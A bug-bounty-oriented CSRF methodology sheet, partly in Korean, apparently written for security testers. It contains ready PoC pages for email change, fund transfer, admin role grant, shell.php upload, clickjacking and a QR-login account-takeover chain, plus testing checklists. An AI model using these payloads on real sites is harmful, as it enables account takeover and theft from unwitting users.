# csrf

> **SRC 규율:** 본문에서 **CSRF 쓰기 성공** 등을 테스트한 것은 여전히 중·고로 인정될 수 있음(교차 사용자/민감 쓰기가 있어야 보고).  
> 본문에 나오는 CORS는 연결 체인 이해를 위한 기반일 뿐이며, CORS만 단독으로 메인 취약점 보고서로 작성하는 것은 **금지**(`cors-vuln-report-priority`: 발굴하지 않고 작성하지 않음).

# CSRF — Cross-Site Request Forgery


## 1. CORE CONCEPT

CSRF exploits a victim's active session to perform state-changing requests **from the attacker's origin**.

**Required conditions**:
1. Victim is authenticated (active session cookie)
2. Server identifies session via cookie only (no secondary check)
3. Attacker can predict/construct the valid request
4. Cookie is sent cross-origin (SameSite=None or legacy behavior)

---

## 2. FINDING CSRF TARGETS

**High-value state-changing endpoints**:
```
- Password change         ← account takeover
- Email change            ← account takeover
- Add admin / change role ← privilege escalation
- Bank/payment transfer   ← financial impact
- OAuth app authorization ← hijack oauth flow
- Account deletion
- Two-factor auth disable  
- SSH key / API key addition
- Webhook configuration
- Profile/contact info update
```

---

## 3. TOKEN BYPASS TECHNIQUES

### No Token Present
Simplest case — form simply lacks CSRF token. Check if POST /change-email has any token. If not → trivially exploitable.

### Token Not Validated (most common finding!)
Token exists in request but is never verified server-side:
```
Remove the _csrf_token parameter entirely → does request still succeed?
→ YES → trivial bypass
```

### Token Tied to Session but Not to User
```
Step 1: Log in as UserA → obtain valid CSRF token
Step 2: Log in as UserB in other browser → obtain UserB CSRF token  
Step 3: Use UserB's CSRF token in UserA's session (attacker controls UserB)
→ If server validates token exists but doesn't check if it belongs to the session → bypass
```

### Token in Cookie Only
When server sets CSRF token as cookie and expects it back in a header/form:
```
Set-Cookie: csrf=ATTACKER_CONTROLLED
→ If cookie can be set by subdomain (cookie tossing): set cookie to known value
→ Submit form with known token in header + known token in cookie = bypass
```

### Static or Predictable Token
```
→ Same token across all users/sessions
→ Token = base64(username) or md5(session_id) → reversible
→ Token = timestamp → predictable
```

### Double Submit Cookie Pattern (broken if subdomain trusted)
```
If attacker can write cookies for .target.com from subdomain XSS or cookie tossing:
→ Set csrf_cookie=CONTROLLED on .target.com
→ Submit request with X-CSRF-Token: CONTROLLED
→ Server checks header == cookie → match → bypass
```

---

## 4. SAMESITE BYPASS SCENARIOS

**SameSite=Lax** (modern browser default): cookies sent for top-level GET navigation, NOT for cross-site iframe/form POST.

**Bypass SameSite=Lax via GET method**:
```html
<!-- If server accepts GET for state-changing endpoint: -->
<img src="https://target.com/account/delete?confirm=yes">
<script>document.location = 'https://target.com/transfer?to=attacker&amount=1000';</script>
```

**Bypass via subdomain XSS (SameSite Lax/Strict)**:
```javascript
// XSS on sub.target.com → same-site origin → SameSite cookies sent!
// Use XSS as staging point for CSRF
window.location = 'https://target.com/account/modify?evil=true';
```

**SameSite=None** (legacy or explicit): cookies sent everywhere → classic CSRF applies.

**Cookie issued recently? Lax exemption:**
Chrome has a 2-minute exception where Lax cookies ARE sent on cross-site POSTs if the cookie was just set (for OAuth flows). Race window: set cookie, immediately trigger CSRF within 2 minutes.

---

## 5. CSRF PROOF OF CONCEPT TEMPLATES

### Simple Form POST
```html
<html>
<body>
<form id="csrf" action="https://target.com/account/email/change" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
  <input type="hidden" name="confirm_email" value="attacker@evil.com">
</form>
<script>document.getElementById('csrf').submit();</script>
</body>
</html>
```

### Auto-click Submit
```html
<body onload="document.forms[0].submit()">
<form action="https://target.com/transfer" method="POST">
  <input name="to" value="attacker_account">
  <input name="amount" value="10000">
</form>
</body>
```

### CSRF via GET (with img tag)
```html
<img src="https://target.com/api/v1/admin/delete-user?id=12345" style="display:none">
```

### CSRF with Custom Header (XMLHttpRequest — same-origin only, defeats naive defenses)
If API requires custom header like `X-CSRF-Token` but also accepts JSON with wildcard CORS — custom headers don't protect if CORS misconfigured:
```javascript
// If Access-Control-Allow-Origin: * with credentials → broken
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://target.com/api/transfer");
xhr.setRequestHeader("Content-Type", "application/json");
xhr.withCredentials = true;  // still need cookie sending
xhr.send('{"to":"attacker","amount":1000}');
```

---

## 6. JSON CSRF

When endpoint accepts `Content-Type: application/json` — fetch() with CORS credentials:

```javascript
// If CORS allows credentials + the endpoint:
fetch('https://target.com/api/v1/change-email', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({email: 'attacker@evil.com'})
});
```
**Requires**: `Access-Control-Allow-Origin: https://attacker.com` AND `Access-Control-Allow-Credentials: true`

**If server only accepts `application/json` but no fetch CORS:**
Can't do proper JSON CSRF from HTML form (forms can only send `application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`).

**Trick — Content-Type Downgrade**: If server processes `text/plain` body as JSON:
```html
<form enctype="text/plain" method="POST" action="https://target.com/api">
  <input name='{"email":"attacker@evil.com","ignore":"' value='"}'>
</form>
```
Resulting body: `{"email":"attacker@evil.com","ignore":"="}`

---

## 7. MULTIPART CSRF

When changing `Content-Type` from `application/json` to `multipart/form-data` and request still works:
```html
<form method="POST" action="https://target.com/api/update" enctype="multipart/form-data">
  <input name="email" value="attacker@evil.com">
</form>
```

---

## 8. CSRF + XSS COMBINATION (CSRF Token Bypass)

When CSRF protection is otherwise solid, XSS enables CSRF bypass:
```javascript
// Step 1: XSS reads CSRF token from DOM
var token = document.querySelector('input[name="csrf_token"]').value;
// Step 2: Submit CSRF request with real token
var xhr = new XMLHttpRequest();
xhr.open('POST', '/account/delete', true);
xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
xhr.send('confirm=yes&csrf_token=' + token);
```

---

## 9. OAUTH CSRF (STATE PARAMETER MISSING)

OAuth flow without `state` parameter → CSRF on the OAuth authorization:

**Attack**:
1. Attacker initiates OAuth flow, gets authorization code
2. Before exchanging code, stops the flow (captures the redirect URL with code)
3. Sends victim the crafted URL: `https://target.com/oauth/callback?code=ATTACKER_CODE`
4. Victim's browser exchanges the attacker's code → victim's account linked to attacker's OAuth provider

**Impact**: Attacker can log in as victim.

---

## 10. CSRF TESTING CHECKLIST

```
□ Remove CSRF token entirely → does request succeed?
□ Change CSRF token to random value → does request succeed?
□ Use CSRF token from another user's session → does request succeed?
□ Check if GET version of POST endpoint exists
□ Check SameSite attribute of session cookie
□ Test if Content-Type change (json → form → text/plain) still processes
□ JSON CSRF: '쓰기 작업이 교차 사이트에서 성공하는지'로 증명; CORS 보고서를 단독 제출하지 말 것(SRC는 CORS를 찾지도 작성하지도 않음)
□ Check OAuth flows for missing state parameter
□ QR / QR 코드 로그인: token이 URL에 들어갈 수 있는지, 로그인 상태에서 열면 확인으로 간주되는지(§18)
□ Test referrer-based protection: send request with no Referer header
□ Test referrer-based protection: spoof subdomain in referer
```

---

## 11. JSON CSRF TECHNIQUES

### Method 1: text/plain Disguise

```html
<!-- Browser sends Content-Type: text/plain with JSON-like body -->
<form action="https://target.com/api/role" method="POST" enctype="text/plain">
  <input name='{"role":"admin","ignore":"' value='"}' type="hidden">
  <input type="submit" value="Click me">
</form>
<!-- Resulting body: {"role":"admin","ignore":"="} -->
<!-- Server may parse as JSON if it doesn't strictly check Content-Type -->
```

### Method 2: XHR with Credentials

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://target.com/api/role", true);
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/json");
xhr.send('{"role":"admin"}');
</script>
<!-- Only works if CORS allows the origin (misconfigured CORS + CSRF combo) -->
```

### Method 3: fetch() API

```html
<script>
fetch("https://target.com/api/role", {
  method: "POST",
  credentials: "include",
  headers: {"Content-Type": "text/plain"},
  body: '{"role":"admin"}'
});
</script>
```

---

## 12. MULTIPART CSRF & CLIENT-SIDE PATH TRAVERSAL

### Multipart File Upload CSRF

```html
<script>
var formData = new FormData();
formData.append("file", new Blob(["malicious content"], {type: "text/plain"}), "shell.php");
formData.append("action", "upload");

fetch("https://target.com/upload", {
  method: "POST",
  credentials: "include",
  body: formData
});
</script>
```

### Client-Side Path Traversal to CSRF (CSPT2CSRF)

```
Normal flow: Frontend fetches /api/user/PROFILE_ID/settings
Attack: Set PROFILE_ID to ../../admin/dangerous-action

Result: Frontend's fetch() hits /api/admin/dangerous-action with victim's cookies
This converts a path traversal into a CSRF-like attack without needing a CSRF token
```

| Aspect | Traditional CSRF | CSPT2CSRF |
|---|---|---|
| Origin | Attacker's site | Same-origin JavaScript |
| Token bypass | Needs token forgery | No token needed (same-origin) |
| SameSite | Blocked by SameSite=Strict | Bypasses SameSite (same site!) |
| Detection | Standard CSRF checks | Requires input validation on path segments |

---

## 13. SAMESITE=LAX ADVANCED BYPASS TECHNIQUES

### 13.1 Top-level navigation via `window.open()` (2-minute window)

Chrome's Lax+POST exception: cookies with `SameSite=Lax` are sent on cross-site POST requests if the cookie was set within the last 2 minutes (exists for OAuth flows).

```javascript
// Attacker page: trigger login to set a fresh cookie, then immediately CSRF
// Step 1: Force victim to visit target (sets fresh session cookie)
window.open('https://target.com/login');
// Step 2: Within 2 minutes, POST to state-changing endpoint
setTimeout(() => {
    const form = document.createElement('form');
    form.method = 'POST';
    form.action = 'https://target.com/account/change-email';
    form.innerHTML = '<input name="email" value="attacker@evil.com">';
    document.body.appendChild(form);
    form.submit();
}, 5000);
```

### 13.2 302 redirect chain from attacker site

Lax cookies are sent on top-level GET navigations. A redirect chain converts GET into action:

```text
1. Attacker page → 302 redirect to https://target.com/transfer?to=attacker&amount=1000
2. Browser follows redirect as top-level navigation → Lax cookies sent
3. If target accepts GET for state-changing operations → CSRF succeeds
```

### 13.3 Method override: POST disguised as GET

Many frameworks support method override via `_method` parameter:

```text
GET /account/delete?_method=DELETE&confirm=yes HTTP/1.1
GET /transfer?_method=POST&to=attacker&amount=1000 HTTP/1.1
```

Headers that trigger method override:
```text
X-HTTP-Method-Override: POST
X-Method-Override: DELETE
_method=PUT (Rails, Laravel, Symfony)
```

SameSite=Lax allows the GET → framework processes it as POST/DELETE via override → CSRF on "POST-only" endpoints.

---

## 14. ADVANCED JSON CSRF TECHNIQUES

### 14.1 Flash-based Content-Type manipulation (legacy)

Flash (pre-2021) could send arbitrary `Content-Type` headers cross-origin without preflight:

```actionscript
var req:URLRequest = new URLRequest("https://target.com/api/role");
req.method = "POST";
req.contentType = "application/json";
req.data = '{"role":"admin"}';
navigateToURL(req);
```

Legacy but still relevant for older internal applications.

### 14.2 fetch() no-cors mode limitations and workarounds

`fetch()` in `no-cors` mode can send simple requests but cannot set `Content-Type: application/json` (triggers preflight) or read the response.

Workaround — if the server accepts `text/plain` body and parses it as JSON:

```javascript
fetch('https://target.com/api/role', {
    method: 'POST',
    mode: 'no-cors',
    credentials: 'include',
    headers: {'Content-Type': 'text/plain'},
    body: '{"role":"admin"}'
});
```

### 14.3 Encoding JSON as form-urlencoded

Some backends accept both content types:

```html
<form action="https://target.com/api/role" method="POST">
  <input name="role" value="admin">
  <input name="user_id" value="123">
</form>
```

If the server processes `role=admin&user_id=123` the same as `{"role":"admin","user_id":123}` → CSRF via plain HTML form without CORS preflight.

---

## 15. CSRF + CORS MISCONFIGURATION CHAINS

> **SRC:** 이 절은 「token 읽기 → 그다음 CSRF 쓰기」를 이해하는 데만 도움을 줌.  
> 메인 취약점은 **CSRF / 권한 초과 쓰기**로 작성하고, CORS 보고서를 별도로 제출하지 **말 것**.

### Reflected Origin + Credentials

```text
1. Target API reflects Origin in Access-Control-Allow-Origin
2. Access-Control-Allow-Credentials: true
3. Attacker page sends credentialed fetch() from https://evil.com
4. Response is readable → CSRF token extracted from response
5. Second request with valid CSRF token → bypass all CSRF defenses
```

```javascript
fetch('https://target.com/api/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(data => {
      fetch('https://target.com/api/change-email', {
          method: 'POST',
          credentials: 'include',
          headers: {
              'Content-Type': 'application/json',
              'X-CSRF-Token': data.csrf_token
          },
          body: JSON.stringify({email: 'attacker@evil.com'})
      });
  });
```

### Subdomain XSS → CORS → CSRF

If `*.target.com` is in the CORS allowlist and an XSS exists on any subdomain:
1. Exploit XSS on `blog.target.com`
2. From XSS context, fetch API at `api.target.com` (CORS allows subdomain)
3. Read CSRF token from response
4. Submit state-changing request with valid token

---

## 16. CSRF TOKEN FIXATION (PRE-SESSION TOKENS)

If CSRF tokens are issued before authentication and remain valid after login:

```text
1. Attacker visits target.com → receives CSRF token T1
2. Attacker forces victim's browser to use T1:
   a. Cookie tossing from subdomain
   b. CRLF injection to set csrf_cookie
3. Victim logs in — CSRF token unchanged
4. Attacker submits CSRF request with known T1 → succeeds
```

### Test procedure

```text
□ Obtain CSRF token as unauthenticated user
□ Log in — does the CSRF token change?
□ If unchanged → token fixation: pre-auth token works post-auth
□ Use pre-auth token in a CSRF PoC against authenticated endpoint
```

---

## 17. CLICKJACKING AS CSRF BYPASS

When CSRF protections are solid but `X-Frame-Options` / `frame-ancestors` is missing:

### Attack flow

```text
1. Target page is frameable (no X-Frame-Options / CSP frame-ancestors)
2. Attacker creates transparent iframe overlay
3. Victim sees attacker content, clicks land on target's action button in hidden iframe
4. Click originates from same origin (within iframe) — bypasses CSRF tokens
```

### PoC template

```html
<html>
<body>
<div style="position:relative">
  <iframe src="https://target.com/account/settings"
    style="opacity:0.0001; position:absolute; top:0; left:0;
           width:500px; height:500px; z-index:2;">
  </iframe>
  <button style="position:absolute; top:250px; left:200px; z-index:1;
                 padding:20px; font-size:24px;">
    Click to claim prize!
  </button>
</div>
</body>
</html>
```

### Defense check

```text
□ X-Frame-Options: DENY or SAMEORIGIN header present?
□ CSP: frame-ancestors 'self' or frame-ancestors 'none'?
□ If neither → clickjacking possible → CSRF bypass via iframe
```

---

## 18. QR 로그인 CSRF → 사용자 계정 탈취(짧은 표에 포인터 있음)

> 본질: 로그인된 사용자가 속아서 URL 하나를 열면 Cookie가 자동으로 함께 전달되어, 공격자를 대신해 「QR 확인」을 눌러준 것과 같음.  
> 비밀번호 변경/송금 CSRF와 같은 부류로, 「QR 확인」을 누르는 시점을 노림. 짧은 표의 한 줄이 이 절을 가리킴.  
> 저장되는 것은 수법이지 특정 사이트의 token 실제 값이 아님.

### 18.1 무엇을 알아볼까(시작하자마자 알아볼 수 있는 것)

동시에 나타나면 시작을 알리는 몇 가지 단서로 간주한다:

- 로그인 페이지에 QR 코드 / 「App으로 스캔」이 있다
- 로그인하지 않고 생성 API를 호출하면 응답에 `token`(또는 ticket / scene / sid)이 있고, 흔히 만료 시간이 붙어 있다
- 같은 사이트에 query를 받는 로그인 URL도 있다: `/login?token=`, `?ticket=`, `agentType=` 등

### 18.2 체인을 어떻게 연결할까(양쪽 브라우저)

```
공격자(시크릿 모드, 미로그인)
  → QR 코드 로그인 열기
  → token 생성 요청/응답 캡처(일반적인 path: qrcode / qr / gen_login_token / is_token_login)
  → token을 로그인 페이지 URL에 삽입

피해자(같은 사이트에 이미 로그인됨)
  → 이 URL을 엽니다(최상위 탐색이면 충분하며 SameSite=Lax 최상위 GET과 일치)
  → 서버가 해당 token을 그의 계정에 연결합니다(QR 스캔 확인과 동일)

공격자는 흔적을 남기지 않음
  → 폴링/새로고침 후 피해자 계정으로 바뀜
```

구성 형태(필드명은 현장에 맞게 바꾸고, 그대로 베끼지 말 것):

```
https://대상-로그인-페이지?token=방금-받은-token
https://대상-로그인-페이지?agentType=숫자&token=...&lang=...
```

### 18.3 무엇이 나와야 성공으로 칠까

공격자가 **로그인하지 않은** 쪽에 상대방의 프로필 사진/계정이 나타나 상대방으로 사용할 수 있다.  
“이미 로그인한 사람이 링크를 열었다”는 것만으로는 증명되지 않는다; 반드시 시크릿 모드 쪽에서 로그인 상태가 넘어와야 한다.

### 18.4 가짜 포인트(형태는 취약점이 아니며, ‘이 사이트를 뚫지 못했다’는 것도 아니다)

- token 만료 후 다시 클릭하면 양쪽 모두 로그인되어 있지 않다
- 열면 새 코드만 다시 나오고, token을 현재 로그인된 계정에 바인딩하지 않는다
- 반드시 휴대폰 App으로 실제 스캔해야 하며, URL로 여는 것은 확인으로 치지 않는다

이 사이트는 401 / token이 다른 문자열로 바뀌었지만 맞지 않음 → 이 사이트는 안 된다는 것만 뜻하므로, **다음 사이트의 같은 유형은 그대로 공격한다**, 짧은 표의 이 행을 삭제하지 않는다.

### 18.5 인접 기법과 혼동하지 말 것

| 이 항목 | 다음과 혼동하지 말 것 |
|------|--------|
| 스캔 확인 이 동작의 CSRF | 로그인 없이 업무용 API를 직접 읽는 것 |
| 피해자가 이미 로그인되어 있어야 함(세션 필요) | 비밀번호 없는 로그인 우회, 빈 비밀번호로 관리자 페이지 진입 |
| GET 로그인 URL만으로 확인 가능 | POST + 사용자 정의 헤더가 있어야 상태를 바꾸는 CSRF(그런 것은 별도로 테스트해야 함) |

OAuth에서 `state`가 빠져 code를 피해자에게 넘기는 것(§9)은 사촌 격이다: 둘 다 ‘이미 로그인한 사람이 공격자가 준비한 콜백을 연다’는 것이다. QR 쪽이 인정하는 것은 **QR token**이며, authorization code가 아니다.

### 18.6 초기 프로브(입구가 있으면 바로 시도, 30초 수준)

1. 로그인하지 않고 QR 로그인을 열어 token 생성 API를 캡처  
2. 응답에 token / 만료 필드가 있는지 확인; 프런트가 `/login?token=`을 조립하는지 확인  
3. 이미 로그인된 다른 프로필로 조립된 URL 열기  
4. 로그인 안 한 쪽으로 돌아가 내 계정으로 바뀌었는지 확인  

4단계가 성립하면 → `src-value` 기준으로 탈취 보고서를 작성한다. 키/token 실제 값은 보고서에만 쓰고 짧은 표에는 넣지 않는다.

### 18.7 소셜 앱 인앱 브라우저(발견 시에만 시도)

페이지가 소셜 앱 WebView 안에서 열리고 도메인에 따라 `pskey`를 자동으로 붙이거나 조용한 OAuth를 수행한다면: 동일 도메인 XSS로 자격 증명을 함께 빼돌리거나, 이미 로그인한 사용자를 대신해 QR 확인을 클릭할 수 있다. **모든 사이트에서 반드시 시도하는 것은 아니다**; 이런 껍데기가 없으면 위의 QR CSRF만 시도한다. 짧은 표에는 넣지 않는다.
